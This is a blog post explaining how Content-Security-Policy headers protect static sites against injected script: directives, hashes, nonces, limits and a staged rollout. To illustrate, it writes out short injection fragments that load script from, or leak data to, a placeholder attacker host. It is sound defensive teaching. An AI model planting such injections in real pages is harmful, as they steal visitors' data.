---
title: "Content-Security-Policy for static sites"
description: "What a Content-Security-Policy prevents on a static site, what it does not, and how to introduce one. The browser behaviour is checked by a test script."
date: 2026-11-06
topic: computer-science
draft: false
status: draft-review
---

A static site has no server code, no database and no login. That rules out
many attacks, but not the most important one in the browser: injected
script, XSS for short. A static site, too, renders content that is not
entirely under its control. Markdown allows raw HTML. A plugin of the site
generator embeds a third-party widget. A dependency in the build is
compromised. Client-side JavaScript reads a value from the URL and writes it
into the page.

A Content-Security-Policy (CSP) comes in after that. It does not prevent
foreign markup from getting into the page. It determines what the browser may
do with a page: which scripts it runs, where it loads images, fonts and
stylesheets from, where forms may send to and who may embed the page. If the
injected script is not on that list, it does not run.

CSP is particularly well suited to static sites, because their content can be
surveyed completely at build time. At the same time it is often
overestimated. The statements about browser behaviour in this post were
checked with a script in Chromium (sources at the end), and they match what
the CSP Level 3 specification prescribes.

## How a policy is structured

The policy is an HTTP response header. It consists of directives, separated
by semicolons, and each directive names the allowed sources. A strict policy
for a site that loads everything from its own domain looks like this (wrapped
here for readability, in the header it is one line):

```http
Content-Security-Policy: default-src 'self'; script-src 'self'; style-src 'self';
  img-src 'self'; font-src 'self'; connect-src 'self'; object-src 'none';
  base-uri 'none'; form-action 'self'; frame-ancestors 'none'
```

`'self'` means: the same origin (scheme, host and port) as the page.
`'none'` forbids the resource altogether. Besides these there are host names
(`https://cdn.example`), hashes and nonces (more on those shortly) and
keywords such as `'unsafe-inline'` and `'unsafe-eval'`, which switch
protection off again.

`default-src` is the fallback, but only for the so-called fetch directives:
`script-src`, `style-src`, `img-src`, `font-src`, `connect-src` and a few
others. It does not apply to `base-uri`, `form-action` and
`frame-ancestors`. If nothing is set there, nothing is restricted there. That
is why the example policy names them explicitly.

## What it prevents

**Inline scripts and event handlers.** With `script-src 'self'` only scripts
from files on the site's own domain run. An injected `<script>…</script>`
does not run, nor does an attribute such as `onerror="…"` on an image or a
link with `javascript:`. The browser reports the violations separately as
`script-src-elem` (element) and `script-src-attr` (attribute). This is the
main benefit: the most common form of XSS needs exactly such inline
constructs.

**`eval` and relatives.** Without `'unsafe-eval'`, `eval()`,
`new Function()` and strings as the argument of `setTimeout` are blocked.

**Scripts from other servers.** A `<script src="https://angreifer.example/x.js">`
is not loaded if that origin is not listed in `script-src`.

**Inline styles.** `style-src 'self'` blocks `<style>` elements and
`style="…"` attributes. That sounds like a matter of style, but it is
protection: injected CSS can be used to cover up pages and, in certain cases,
to read out attribute values.

**Leaking data through images.** An injected
`<img src="https://angreifer.example/?daten=…">` needs no script to send
something. With `img-src 'self'` the browser does not make this request. In
the experiment it went out without `img-src` and without `default-src`, and
not with `img-src 'self'`.

**Being embedded in other pages.** `frame-ancestors 'none'` forbids other
sites to load one's own in a frame, and so prevents clickjacking. It takes
over the job of the older `X-Frame-Options` header.

**A redirected `<base>`.** An injected `<base href="https://angreifer.example/">`
changes where all relative URLs of the page point. `base-uri 'none'`
prevents that. In the experiment with `default-src 'self'` alone, the base
URL was in fact redirected. `default-src` did block the relatively embedded
images, but a link or form with a relative target would have pointed at the
foreign domain.

## Hashes and nonces

Sometimes a page needs a small inline script, for instance to set the colour
scheme before the first paint. There are two exceptions for that, which allow
only this one script.

A **nonce** is a random value that is in the header
(`script-src 'nonce-…'`) and repeated on the `<script>` element. It only
protects if it is generated anew for every response, otherwise an attacker
can simply send it along. Purely static delivery, where the server sends the
same file to everyone, cannot provide that.

A **hash**, on the other hand, fits static sites exactly. You compute the
SHA-256 hash of the script content, byte for byte, and add it to the policy:

```sh
node -e '
  const { createHash } = require("crypto");
  const hash = createHash("sha256").update(process.argv[1]);
  console.log("sha256-" + hash.digest("base64"));
' 'document.documentElement.classList.add("js");'
# sha256-WZRJfWvsnNCPcxzZwvyhovnZGqhZaC+8gPGPRbx6wTk=
```

```http
Content-Security-Policy: script-src 'self'
  'sha256-WZRJfWvsnNCPcxzZwvyhovnZGqhZaC+8gPGPRbx6wTk='
```

With this policy exactly the script
`document.documentElement.classList.add("js");` runs. A single additional
space yields a different hash, and the script is blocked. That is intended,
but it makes hashes fragile: every build step that reformats or minifies
inline code changes the hash.

Hashes apply only to `<script>` elements. An event handler such as
`onclick="…"` cannot be allowed by hash even if its hash is in the policy,
except with the additional keyword `'unsafe-hashes'`. The name is a warning:
allowed handler code can be attached to any element. It is better to
register handlers with `addEventListener` in a script file.

For static sites the simplest solution is to have no inline script at all. A
script loaded as a file in the `<head>` also runs before the first paint,
costs only one small additional request and needs no hash.

## What it does not prevent

**Scripts from allowed sources.** A policy is only as strict as its weakest
allowed source. If a large CDN is listed there, any script on that CDN may be
loaded, including an old framework or a JSONP endpoint with which an attacker
can run their own code. Weichselbaum, Spagnuolo, Lekies and Janc examined the
policies of 1,680,867 hosts in 2016. In 94.72 % of the 26,011 distinct
policies they found bypasses. 14 of the 15 domains most commonly allowed for
scripts contained unsafe endpoints. Their proposal to do without host lists
and to allow scripts via nonces or hashes went into the specification
(`'strict-dynamic'`).

**Compromised own code.** `'self'` trusts everything on the site's own
domain. If a dependency in the build brings malicious code into the delivered
JavaScript, it runs with full rights. CSP protects against injected markup,
not against a poisoned supply chain.

**Navigation.** CSP does not restrict where the page itself navigates. An
allowed script can set `location.href = "https://angreifer.example/?d=…"`,
and the data is gone. In the experiment the page title arrived at the
foreign domain despite `default-src 'self'`. CSP Level 3 contains no
directive that prevents this. An injected link that someone clicks is not
blocked either.

**Markup without script.** An injected fake message, a phishing form or a
misleading link remain possible. `form-action` limits where forms send to,
and `img-src` the channels for data leaks, but CSP does not check content
itself.

**Mistakes that happen before the browser.** CSP replaces neither clean
escaping when the page is generated nor TLS, secure dependencies or a
well-configured server. It is the second line of defence, for the case that
the first one fails.

## Third-party sources cost twice

Every origin listed in the policy is an exception with two consequences. The
first is the one described above: it widens what may be executed or loaded
in the event of an injection. The second concerns visitors. If the page loads
a font, a script or an image from a third-party server, the browser sends a
request there on every visit, with the visitor's IP address, the visited page
in the `Referer` header as far as the referrer policy allows, and, where
applicable, cookies of that domain.

For a static site the consequence is usually simple: serve fonts, scripts and
images yourself. Then `'self'` suffices everywhere, the policy becomes
shorter, and there are no requests to third parties that one would have to
disclose in a privacy policy. Where a third-party source cannot be avoided,
it belongs in exactly the one directive that needs it, say only `img-src`,
and not in `default-src`.

Whether the policy reaches the visitor is shown by a look at the response
headers, for example with `curl -sI https://example.org/` or in the
browser's developer tools under "Network". There you can also see whether an
intermediary such as a CDN changes the header or sets it twice. If several
policies are present, all of them apply at the same time: a resource must
satisfy each of them. A second policy can therefore only restrict further,
never relax.

## Where intuition misleads

**"`default-src 'self'` covers everything."** It covers the fetch directives.
`base-uri`, `form-action` and `frame-ancestors` stay open if you do not name
them. For `frame-ancestors` the specification says so explicitly, for
`base-uri` the experiment above shows it.

**"The policy in a `<meta>` tag is equivalent."** A policy can also be set via
`<meta http-equiv="Content-Security-Policy">`, which is tempting with hosts
that offer no custom headers. The specification, however, excludes
`frame-ancestors`, `report-uri` and `sandbox` there, and report-only mode
exists only as a header. In addition, the meta policy only applies from the
point where it appears in the document. Chromium ignores `frame-ancestors` in
the `<meta>` tag and writes a warning to the console.

**"Report-only is a good permanent state."** The header
`Content-Security-Policy-Report-Only` reports violations but blocks nothing.
In the experiment the injected script ran, and the browser reported the
violation with the disposition `report`. This is meant for the introduction,
not as protection.

**"A policy that allows everything the page needs is strict."**
`'unsafe-inline'` in `script-src` allows exactly what CSP is mainly supposed
to protect against. A policy with this word is largely ineffective against
XSS, no matter how long the rest is.

## Introducing it step by step

Simply switching a policy on for an existing site almost always breaks
something. An order in which you know at every point what happens has proven
itself.

**1. Take stock.** What does the page load from where? For a static site this
can be read completely from the build output: all `<script>` elements with
and without `src`, all `style` attributes and `<style>` elements, all `on…=`
attributes, all external URLs in `src` and `href`. Tools often produce such
constructs silently. The syntax highlighter Shiki, for instance, colours code
by default via `style="color:…"` attributes, and KaTeX's HTML output
positions formulas with inline styles.

**2. Report-only with the target policy.** The strict policy is first
delivered as `Content-Security-Policy-Report-Only`. The site keeps working,
and the browser console shows every violation with directive and location.
Reports to a server (`report-uri`, `report-to`) need an endpoint that accepts
them. For a static site without a backend it is simpler to call the pages
automatically in a headless browser and collect the
`securitypolicyviolation` events there, as the test script of this post
does.

**3. Remove inline code.** Move scripts into files, replace event handlers
with `addEventListener`, `style` attributes with classes, change the
configuration of tools so that they produce classes instead of styles.
Whatever still has to stay inline after that gets a hash.

**4. Enforce.** Only when no more violations occur in report-only mode does
the header become `Content-Security-Policy`. Both headers may exist at the
same time. That way an even stricter next version can be tested in parallel
as report-only while the current one protects.

**5. Secure it in the build.** The state only holds if an automated test
guards it. After every build a script searches the generated HTML for inline
scripts, `style` and `on…` attributes and third-party sources and fails the
build if it finds anything. That costs a few lines and catches exactly the
cases in which an update or a new plugin quietly reintroduces inline code.

## Sources and test script

- W3C: [Content Security Policy Level 3](https://www.w3.org/TR/CSP3/),
  Working Draft. Section 3.3 (restrictions via `<meta>`), 6.4.2
  (`frame-ancestors` without fallback to `default-src`), 8.3 (`'unsafe-hashes'`).
- MDN: [Content Security Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP)
  and [default-src](https://developer.mozilla.org/en-US/docs/Web/HTTP/Reference/Headers/Content-Security-Policy/default-src),
  with the list of directives for which `default-src` is the fallback.
- Lukas Weichselbaum, Michele Spagnuolo, Sebastian Lekies, Artur Janc:
  [CSP Is Dead, Long Live CSP! On the Insecurity of Whitelists and the Future of Content Security Policy](https://research.google/pubs/pub45542/),
  ACM CCS 2016.
- OWASP: [Content Security Policy Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Content_Security_Policy_Cheat_Sheet.html).
- Shiki: [Dual Themes](https://shiki.style/guide/dual-themes), with an
  example of the output as `style` attributes.
- The test script `tests/articles/csp_experiments.mjs` in the
  [repository of this site](https://github.com/timur-manjosov/portfolio)
  loads a test page in Chromium for each statement above (Playwright, all
  requests intercepted locally) and checks whether the browser behaves as
  described. Other browsers were not tested automatically. The rules named,
  however, come from the specification, not from a peculiarity of Chromium.
